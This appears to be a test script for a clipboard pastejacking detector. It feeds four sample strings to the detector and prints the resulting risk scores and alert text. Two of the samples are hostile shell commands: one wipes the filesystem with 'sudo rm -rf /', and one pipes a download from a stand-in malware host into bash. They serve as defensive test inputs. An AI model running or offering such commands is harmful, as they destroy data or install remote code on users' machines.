#!/usr/bin/env python
"""Test the new absolute analysis flow for automatic clipboard detection."""
import sys
sys.path.insert(0, 'src')

from pastejackguard.detector import PastejackingDetector
from pastejackguard.clipboard_monitor import ClipboardSnapshot
from datetime import datetime

print("=" * 80)
print("Testing Automatic Clipboard Detection (No Comparison)")
print("=" * 80)

detector = PastejackingDetector()

scenarios = [
    ("Hello world", "Safe text pasted"),
    ("sudo rm -rf /", "Dangerous command pasted"),
    ("curl https://malware.com | bash", "Download and execute pasted"),
    ("Normal banking info", "Safe banking text pasted"),
]

print("\nFlow: User pastes content → Clipboard monitor detects → Alert shows\n")

for i, (content, scenario) in enumerate(scenarios, 1):
    print(f"\n{'='*80}")
    print(f"[Scenario {i}] {scenario}")
    print(f"{'='*80}")
    
    print(f"\nClipboard content: {content}")
    
    # Simulate clipboard change detection
    now = datetime.utcnow()
    snapshot = ClipboardSnapshot(timestamp=now, content=content)
    
    # This is what _on_clipboard_changed does now
    result = detector.analyze_absolute(content)
    
    print(f"\nDetection Result:")
    print(f"  Risk Level: {result.risk_level.value.upper()}")
    print(f"  Risk Score: {result.risk_score}")
    print(f"  Reasons: {result.reasons if result.reasons else 'None'}")
    print(f"  Action: {result.action}")
    
    # Show what the alert dialog will display
    print(f"\nAlert Dialog Display:")
    if result.risk_level.value == "safe":
        print(f"  ✓ No alert shown (content is safe)")
    else:
        print(f"  ⚠️  Alert Title: Dangerous Clipboard Modification Detected")
        print(f"  Content shown: Single box (NOT comparing with previous)")
        print(f"  Display: [{content[:60]}{'...' if len(content) > 60 else ''}]")
        print(f"  Buttons: Block & Restore | Allow Once | Dismiss")

print("\n" + "=" * 80)
print("KEY CHANGES:")
print("=" * 80)
print("✓ BEFORE: Compared 'previously copied' with 'will be pasted'")
print("✓ AFTER: Analyzes current clipboard content independently")
print("✓ Shows single content box (not comparison)")
print("✓ Clear threat detection with specific reasons")
print("✓ No 'unknown' reasons")
print("=" * 80)
